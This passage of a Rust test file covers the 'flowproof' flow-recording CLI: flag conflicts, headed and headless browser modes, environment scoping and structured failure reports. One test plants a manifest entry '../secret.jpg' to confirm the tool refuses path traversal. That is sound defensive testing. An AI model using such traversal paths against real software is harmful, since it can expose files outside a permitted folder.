        let mut args = vec!["flowproof", "record", "insurance.flow.yaml"];
        args.extend_from_slice(extra);
        Cli::try_parse_from(args)
    };
    assert!(matches!(
        record(&["--resume", "--note", "  the green banner  "])
            .expect("parses")
            .command,
        Command::Record { note: Some(note), .. } if note == "the green banner"
    ));
    assert!(
        record(&["--note", "the green banner"]).is_err(),
        "a note is about a recording that is being resumed"
    );
    assert!(record(&["--resume", "--note", "   "]).is_err());
    let long = "x".repeat(MAX_NOTE_CHARS + 1);
    assert!(record(&["--resume", "--note", long.as_str()]).is_err());
}

#[test]
fn author_from_video_checks_alone_but_drafts_only_with_app_name_and_out() {
    assert!(Cli::try_parse_from(["flowproof", "author-from-video", "demo.mp4", "--check"]).is_ok());
    assert!(Cli::try_parse_from(["flowproof", "author-from-video", "demo.mp4"]).is_err());
    assert!(Cli::try_parse_from([
        "flowproof",
        "author-from-video",
        "demo.mp4",
        "--app",
        "web",
        "--name",
        "Order",
        "--out",
        "order.flow.yaml",
        "--url",
        "https://shop.example.test/",
    ])
    .is_ok());
}

#[test]
fn author_from_video_writes_frames_alone_and_never_with_check() {
    let frames = |extra: &[&str]| {
        let mut args = vec![
            "flowproof",
            "author-from-video",
            "demo.mp4",
            "--frames-out",
            "f",
        ];
        args.extend_from_slice(extra);
        Cli::try_parse_from(args)
    };
    assert!(frames(&[]).is_ok());
    assert!(frames(&["--json"]).is_ok());
    assert!(frames(&["--check"]).is_err());
}

#[test]
fn frames_dir_drafts_without_a_video_and_never_with_one() {
    let draft = ["--app", "web", "--name", "N", "--out", "n.flow.yaml"];
    let mut args = vec!["flowproof", "author-from-video", "--frames-dir", "f"];
    args.extend_from_slice(&draft);
    assert!(Cli::try_parse_from(&args).is_ok());
    args.push("demo.mp4");
    assert!(Cli::try_parse_from(&args).is_err());
    assert!(Cli::try_parse_from([
        "flowproof",
        "author-from-video",
        "--frames-dir",
        "f",
        "--check"
    ])
    .is_err());
}

#[test]
fn frames_dir_reads_only_files_inside_its_folder() {
    let dir = std::env::temp_dir().join(format!("flowproof-frames-dir-{}", std::process::id()));
    std::fs::create_dir_all(&dir).expect("dir");
    std::fs::write(
        dir.join("manifest.json"),
        r#"{"duration_ms": 1000, "frames": [{"file": "../secret.jpg", "at_ms": 0}]}"#,
    )
    .expect("manifest");
    let err = cmd_author_from_frames_dir(
        &dir,
        Some("web".into()),
        Some("n".into()),
        None,
        Some(dir.join("n.flow.yaml")),
        false,
    )
    .expect_err("refused");
    assert!(err.contains("not a file in that folder"), "{err}");
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn frames_out_refuses_a_folder_that_already_holds_files() {
    let dir = std::env::temp_dir().join(format!("flowproof-frames-out-{}", std::process::id()));
    std::fs::create_dir_all(&dir).expect("dir");
    std::fs::write(dir.join("001.jpg"), b"old").expect("file");
    let err = cmd_video_frames_out(Path::new("missing.mp4"), &dir, false).expect_err("refused");
    assert!(err.contains("not empty"), "{err}");
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn resume_and_reuse_do_not_combine() {
    assert!(Cli::try_parse_from(["flowproof", "record", "a.flow.yaml", "--resume"]).is_ok());
    assert!(
        Cli::try_parse_from(["flowproof", "record", "a.flow.yaml", "--resume", "--reuse"]).is_err()
    );
}

#[test]
fn the_repair_prompt_names_each_passed_flow_step_once() {
    let step = |intent: &str| -> flowproof_trace::Step {
        serde_json::from_value(serde_json::json!({
            "id": "s0001",
            "intent": intent,
            "action": {"type": "click", "params": {}},
            "selectors": [],
            "sync": {"pre": [], "post": []},
            "artifacts": {},
        }))
        .expect("a minimal step")
    };
    assert_eq!(
        passed_intents(&[
            step("Fill in the email and continue"),
            step("Fill in the email and continue"),
            step("Save the profile"),
        ]),
        ["Fill in the email and continue", "Save the profile"]
    );
    assert!(passed_intents(&[]).is_empty());
}

#[test]
fn keep_open_is_explicit_on_record_and_run() {
    let record = Cli::try_parse_from(["flowproof", "record", "insurance.flow.yaml", "--keep-open"])
        .expect("record flag parses");
    assert!(matches!(
        record.command,
        Command::Record {
            keep_open: true,
            ..
        }
    ));

    let run = Cli::try_parse_from(["flowproof", "run", "insurance.flow.yaml", "--keep-open"])
        .expect("run flag parses");
    assert!(matches!(
        run.command,
        Command::Run {
            keep_open: true,
            ..
        }
    ));

    let default = Cli::try_parse_from(["flowproof", "record", "insurance.flow.yaml"])
        .expect("default parses");
    assert!(matches!(
        default.command,
        Command::Record {
            keep_open: false,
            ..
        }
    ));

    assert!(
        Cli::try_parse_from([
            "flowproof",
            "record",
            "insurance.flow.yaml",
            "--keep-open",
            "--json",
        ])
        .is_err(),
        "interactive waiting and machine-readable output must not mix"
    );
}

#[test]
fn repair_attempts_is_bounded_and_excludes_no_repair() {
    let record = |extra: &[&str]| {
        let mut args = vec!["flowproof", "record", "insurance.flow.yaml"];
        args.extend_from_slice(extra);
        Cli::try_parse_from(args)
    };
    assert!(matches!(
        record(&["--repair-attempts", "5"])
            .expect("in range")
            .command,
        Command::Record {
            repair_attempts: Some(5),
            ..
        }
    ));
    assert!(matches!(
        record(&[]).expect("default parses").command,
        Command::Record {
            repair_attempts: None,
            ..
        }
    ));
    for out_of_range in ["0", "11"] {
        assert!(
            record(&["--repair-attempts", out_of_range]).is_err(),
            "{out_of_range} is outside 1-10"
        );
    }
    assert!(
        record(&["--repair-attempts", "2", "--no-repair"]).is_err(),
        "a budget for a loop that is switched off is a contradiction"
    );
}

#[test]
fn an_unset_repair_budget_keeps_the_default_of_three() {
    assert_eq!(RepairBudget::new(None).max_attempts, 3);
    assert_eq!(
        RepairBudget::new(Some(7)),
        RepairBudget {
            max_attempts: 7,
            used: 0
        }
    );
}

#[test]
fn keep_open_rejects_suites_and_retries_before_execution() {
    let dir = std::env::temp_dir().join("flowproof-keep-open-suite-test");
    std::fs::create_dir_all(&dir).expect("temp directory");
    assert_eq!(
        run_cli(["run", &dir.to_string_lossy(), "--keep-open"]),
        EXIT_ERROR,
        "a suite must not pause once per flow"
    );
    std::fs::remove_dir_all(&dir).ok();

    assert_eq!(
        run_cli([
            "run",
            "insurance.flow.yaml",
            "--keep-open",
            "--retries",
            "1",
        ]),
        EXIT_ERROR,
        "inspection is one final attempt, not every retry"
    );
}

#[test]
fn record_defaults_headed_run_defaults_headless() {
    const KEY: &str = "FLOWPROOF_HEADED";
    let restore = std::env::var_os(KEY);
    std::env::remove_var(KEY);

    assert!(
        resolve_headed(false, false, true),
        "record's default is headed"
    );
    assert!(
        !resolve_headed(false, false, false),
        "run's default stays headless"
    );

    match restore {
        Some(value) => std::env::set_var(KEY, value),
        None => std::env::remove_var(KEY),
    }
}

/// Keeping a browser and showing it are separate: `--leave-open` and
/// `--attach` take `--headless`, which used to be refused.
#[test]
fn a_kept_browser_can_be_headless() {
    for kept in ["--leave-open", "--attach"] {
        for visibility in ["--headless", "--headed"] {
            assert!(
                Cli::try_parse_from([
                    "flowproof",
                    "run",
                    "shop.flow.yaml",
                    kept,
                    "shop.session.json",
                    visibility,
                ])
                .is_ok(),
                "{kept} must accept {visibility}"
            );
        }
    }
}

/// With no flag a kept browser is shown, as it always was; `--headless`
/// hides it.
#[test]
fn a_kept_browser_is_shown_unless_headless_is_asked_for() {
    // Neither answer depends on an ambient FLOWPROOF_HEADED, so this
    // leaves the environment alone.
    let kept = true;
    assert!(
        resolve_headed(false, false, kept),
        "a kept browser's default is shown"
    );
    assert!(
        !resolve_headed(false, true, kept),
        "--headless must hide a kept browser"
    );
}

#[test]
fn explicit_flag_overrides_ambient_env_and_default() {
    const KEY: &str = "FLOWPROOF_HEADED";
    let restore = std::env::var_os(KEY);
    std::env::set_var(KEY, "1");

    assert!(
        !resolve_headed(false, true, true),
        "--headless must win over an ambient FLOWPROOF_HEADED and a headed default"
    );
    assert!(
        resolve_headed(true, false, false),
        "--headed must win even against run's headless default"
    );

    match restore {
        Some(value) => std::env::set_var(KEY, value),
        None => std::env::remove_var(KEY),
    }
}

#[test]
fn headed_and_headless_flags_are_mutually_exclusive() {
    assert!(
        Cli::try_parse_from([
            "flowproof",
            "record",
            "insurance.flow.yaml",
            "--headed",
            "--headless",
        ])
        .is_err(),
        "record must reject contradictory visibility flags"
    );
    assert!(
        Cli::try_parse_from([
            "flowproof",
            "run",
            "insurance.flow.yaml",
            "--headed",
            "--headless",
        ])
        .is_err(),
        "run must reject contradictory visibility flags"
    );
}

#[test]
fn headless_conflicts_with_keep_open() {
    assert!(
        Cli::try_parse_from([
            "flowproof",
            "run",
            "insurance.flow.yaml",
            "--headless",
            "--keep-open",
        ])
        .is_err(),
        "keep-open implies a visible browser, so --headless contradicts it"
    );
}

/// `--agent`, `--sap`, `--fiori`, and `--ai` are mutually exclusive on
/// `doctor`, enforced by clap before any handler runs.
#[test]
fn doctor_agent_conflicts_with_sap() {
    assert!(
        Cli::try_parse_from(["flowproof", "doctor", "--agent", "./start-agent", "--sap"]).is_err(),
        "--agent and --sap answer different questions and must not combine"
    );
}

#[test]
fn doctor_agent_conflicts_with_fiori() {
    assert!(
        Cli::try_parse_from(["flowproof", "doctor", "--agent", "./start-agent", "--fiori"])
            .is_err()
    );
}

#[test]
fn doctor_sap_conflicts_with_fiori() {
    assert!(Cli::try_parse_from(["flowproof", "doctor", "--sap", "--fiori"]).is_err());
}

#[test]
fn doctor_ai_conflicts_with_the_other_modes() {
    assert!(Cli::try_parse_from(["flowproof", "doctor", "--ai", "--sap"]).is_err());
    assert!(Cli::try_parse_from(["flowproof", "doctor", "--ai", "--fiori"]).is_err());
    assert!(
        Cli::try_parse_from(["flowproof", "doctor", "--ai", "--agent", "./start-agent"]).is_err()
    );
}

/// The documented onboarding invocation
/// (`docs/agent-testing.md:139`) must keep parsing exactly as it always
/// has - `--agent` moved from required to optional to make room for
/// `--sap`/`--fiori`, and that move must not disturb this.
#[test]
fn doctor_agent_alone_still_parses() {
    assert!(Cli::try_parse_from(["flowproof", "doctor", "--agent", "./start-agent"]).is_ok());
}

#[test]
fn doctor_sap_alone_parses() {
    assert!(Cli::try_parse_from(["flowproof", "doctor", "--sap"]).is_ok());
}

#[test]
fn doctor_fiori_alone_parses() {
    assert!(Cli::try_parse_from(["flowproof", "doctor", "--fiori"]).is_ok());
}

#[test]
fn doctor_ai_alone_parses() {
    assert!(Cli::try_parse_from(["flowproof", "doctor", "--ai"]).is_ok());
}

/// clap accepts `doctor` with none of the four - that's deliberate
/// (there is no natural default among them), so the "pick one" error is
/// `run_cli`'s job, not clap's. Covered separately below.
#[test]
fn doctor_with_none_of_the_four_parses_but_run_cli_rejects_it() {
    assert!(Cli::try_parse_from(["flowproof", "doctor"]).is_ok());
    assert_eq!(
        run_cli(["doctor"]),
        EXIT_ERROR,
        "run_cli must name the missing choice rather than panic or silently no-op"
    );
}

#[test]
fn headed_mode_environment_is_scoped_to_the_command() {
    const KEY: &str = "FLOWPROOF_HEADED";
    let restore = std::env::var_os(KEY);

    std::env::remove_var(KEY);
    let visible_inside = with_headed_mode(true, || std::env::var_os(KEY).is_some());
    assert!(visible_inside, "the adapter sees the scoped flag");
    assert!(
        std::env::var_os(KEY).is_none(),
        "the flag is restored after"
    );

    std::env::set_var(KEY, "1");
    let hidden_inside = with_headed_mode(false, || std::env::var_os(KEY).is_some());
    assert!(
        !hidden_inside,
        "an explicit headless resolution must force-remove an ambient flag"
    );
    assert_eq!(
        std::env::var_os(KEY).as_deref(),
        Some(std::ffi::OsStr::new("1")),
        "the prior ambient value is restored after"
    );

    match restore {
        Some(value) => std::env::set_var(KEY, value),
        None => std::env::remove_var(KEY),
    }
}

#[test]
fn keep_open_environment_is_scoped_to_the_command() {
    const KEY: &str = "FLOWPROOF_KEEP_BROWSER_OPEN";
    let restore = std::env::var_os(KEY);
    std::env::remove_var(KEY);
    let visible_inside = with_keep_browser_open(true, || std::env::var_os(KEY).is_some());
    assert!(visible_inside, "the adapter sees the scoped flag");
    assert!(
        std::env::var_os(KEY).is_none(),
        "the flag is restored after"
    );
    if let Some(value) = restore {
        std::env::set_var(KEY, value);
    }
}

#[test]
fn cli_accepts_opt_in_video_with_low_detail() {
    let cli = Cli::try_parse_from([
        "flowproof",
        "run",
        "demo.flow.yaml",
        "--recording-detail",
        "low",
        "--video",
        "--highlight-cursor",
    ])
    .expect("recording controls parse");
    match cli.command {
        Command::Run {
            recording_detail,
            video,
            highlight_cursor,
            ..
        } => {
            assert_eq!(recording_detail, RecordingDetailArg::Low);
            assert!(video);
            assert!(highlight_cursor);
        }
        _ => panic!("expected run command"),
    }

    let default = Cli::try_parse_from(["flowproof", "run", "demo.flow.yaml"])
        .expect("default recording controls parse");
    assert!(matches!(default.command, Command::Run { video: false, .. }));
}

#[test]
fn parse_env_lines_is_dotenv_ish_and_strict() {
    let pairs = parse_env_lines(
        "# minted by datamaker\nMATERIAL=100-100\n\nNET_PRICE=123.45\n  PLANT=1010\n",
    )
    .expect("well-formed output parses");
    assert_eq!(
        pairs,
        vec![
            ("MATERIAL".to_string(), "100-100".to_string()),
            ("NET_PRICE".to_string(), "123.45".to_string()),
            ("PLANT".to_string(), "1010".to_string()),
        ]
    );
    // Values are verbatim — an equals sign inside the value survives.
    let pairs = parse_env_lines("QUERY=a=b\n").expect("parses");
    assert_eq!(pairs[0].1, "a=b");

    let err = parse_env_lines("MATERIAL=1\nnot key value\n").expect_err("malformed fails");
    assert!(err.contains("line 2"), "names the line: {err}");
    let err = parse_env_lines("2BAD=x\n").expect_err("bad name fails");
    assert!(err.contains("invalid name"), "{err}");
}

#[test]
fn record_failure_json_keeps_the_clarification_payload() {
    let c = flowproof_agent::Clarification {
        step: "make required field changes".into(),
        step_index: 3,
        stage: flowproof_agent::ClarifyStage::NoModel,
        reason: "no model backend".into(),
        capture_reference: None,
        capture_candidates: vec![],
        rules_error: Some("no rule matches".into()),
        completed_steps: vec![],
        scene: vec![],
        hint: flowproof_agent::Clarification::HINT.into(),
    };
    let err = flowproof_agent::RecordError::NeedsClarification(Box::new(c)).into();
    let payload = record_failure_json(&err);
    assert_eq!(
        payload["needs_clarification"]["step"],
        "make required field changes"
    );
    assert_eq!(payload["needs_clarification"]["stage"], "no_model");
    assert_eq!(payload["failure"]["kind"], "needs_clarification");

    // Every other failure is structured too, never a bare stderr line.
    let other = flowproof_agent::RecordError::UnknownApp("oracle".into()).into();
    let payload = record_failure_json(&other);
    assert_eq!(payload["failure"]["kind"], "flow_setup");
    assert!(payload["error"]
        .as_str()
        .expect("error is a string")
        .contains("oracle"));
    assert!(payload.get("needs_clarification").is_none());
}

/// A missing browser reaches the CLI as a message, wrapped by whatever
/// built the driver; it must still come out as its own kind, with the
/// two ways to fix it, and every other setup failure must not.
#[test]
fn a_missing_browser_is_its_own_setup_failure() {
    let missing = flowproof_adapters::AdapterError::NoBrowser("none installed".into());
    let payload = setup_failure_json(&format!("opening the browser: {missing}"));
    assert_eq!(payload["failure"]["kind"], "no_browser");
    let hint = payload["failure"]["hint"]
        .as_str()
        .expect("hint is a string");
    assert!(
        hint.contains("Install") && hint.contains("CHROME"),
        "{hint}"
    );

    let other = setup_failure_json("spec has no url");
    assert_eq!(other["failure"]["kind"], "flow_setup");
}

/// The hint for a refused key points at the key, never at the step.
#[test]
fn a_refused_key_reports_model_auth_with_a_key_hint() {
    let err = flowproof_agent::RecordError::Agent(flowproof_agent::AgentError::ModelRefusedKey {
        provider: "Anthropic".into(),
        status: 401,
        detail: ": invalid x-api-key".into(),
    })
    .into();
    let payload = record_failure_json(&err);
    assert_eq!(payload["failure"]["kind"], "model_auth");
    let hint = payload["failure"]["hint"]
        .as_str()
        .expect("hint is a string");
    assert!(hint.contains("flowproof config ai"), "{hint}");
    assert!(!hint.contains("Name the field"), "{hint}");
}

#[test]
fn a_step_sap_refused_reports_sap_s_own_message() {
    let err = flowproof_agent::LocatedRecordError {
        error: flowproof_agent::RecordError::ElementNotFound {
            intent: "Enter the material".into(),
            selector: "id:wnd[0]/usr/ctxtRMMG1-MATNR".into(),
            hint: None,
        },
        completed: Vec::new(),
        at: Box::new(flowproof_agent::FailurePoint {
            step: Some(flowproof_agent::FailedStep {
                number: 4,
                id: "s0004".into(),
                intent: "Enter the material".into(),
            }),
            screen: Some(flowproof_driver::FailureScreen {
                title: Some("Create Material (Initial Screen)".into()),
                transaction: Some("MM01".into()),
                status: Some(flowproof_driver::StatusMessage {
                    severity: "error".into(),
                    text: "Material TEST-1 does not exist".into(),
                }),
                ..Default::default()
            }),
        }),
    };
    let payload = record_failure_json(&err);
    let failure = &payload["failure"];
    assert_eq!(failure["kind"], "rejected_by_app");
    assert_eq!(failure["step"]["id"], "s0004");
    assert_eq!(failure["screen"]["transaction"], "MM01");
    assert_eq!(
        failure["screen"]["status"]["text"],
        "Material TEST-1 does not exist"
    );
    assert!(failure["hint"]
        .as_str()
        .expect("hint is a string")
        .contains("Material TEST-1 does not exist"));
}

#[test]
fn a_missing_field_names_the_screen_or_the_popup_over_it() {
    let screen = flowproof_driver::FailureScreen {
        title: Some("Create Sales Order".into()),
        transaction: Some("VA01".into()),
        ..Default::default()
    };
    let hint = failure_hint("element_not_found", Some(&screen));
    assert!(hint.contains("\"Create Sales Order\" (VA01)"), "{hint}");

    let covered = flowproof_driver::FailureScreen {
        popup: Some(flowproof_driver::PopupText {
            title: "Information".into(),
            text: "Pricing date is in the past".into(),
        }),
        ..screen
    };
    let hint = failure_hint("element_not_found", Some(&covered));
    assert!(hint.contains("\"Information\""), "{hint}");
    // A warning on the status bar is not a refusal.
    assert_eq!(
        failure_kind("element_not_found", Some(&covered)),
        "element_not_found"
    );
}

#[test]
fn order_specs_honors_the_manifest_then_falls_back_to_sorted() {
    let dir = Path::new("/suite");
    let mut specs = vec![
        PathBuf::from("/suite/z/last.flow.yaml"),
        PathBuf::from("/suite/a/unlisted.flow.yaml"),
        PathBuf::from("/suite/smoke/login.flow.yaml"),
    ];
    order_specs(
        &mut specs,
        dir,
        &[
            "smoke/login.flow.yaml".to_string(),
            "z/last.flow.yaml".to_string(),
        ],
    );
    assert_eq!(
        specs,
        vec![
            PathBuf::from("/suite/smoke/login.flow.yaml"), // listed 1st
            PathBuf::from("/suite/z/last.flow.yaml"),      // listed 2nd
            PathBuf::from("/suite/a/unlisted.flow.yaml"),  // unlisted, sorted after
        ]
    );
}

#[test]
fn order_specs_is_a_noop_without_an_order() {
    let mut specs = vec![
        PathBuf::from("/s/b.flow.yaml"),
        PathBuf::from("/s/a.flow.yaml"),
    ];
    let before = specs.clone();
    order_specs(&mut specs, Path::new("/s"), &[]);
    assert_eq!(specs, before);
}

#[test]
fn default_trace_path_strips_flow_suffix() {
    assert_eq!(
        default_trace_path(Path::new("flows/calc.flow.yaml")),
        PathBuf::from("flows/calc.trace.jsonl")
    );
    assert_eq!(
        default_trace_path(Path::new("other.yaml")),
        PathBuf::from("other.trace.jsonl")
    );
}

#[test]
fn missing_trace_is_a_clean_error() {
    let code = run_cli(["run", "/nonexistent/calc.flow.yaml"]);
    assert_eq!(code, EXIT_ERROR);
}

#[test]
fn help_exits_zero() {
    assert_eq!(run_cli(["--help"]), EXIT_PASS);
}
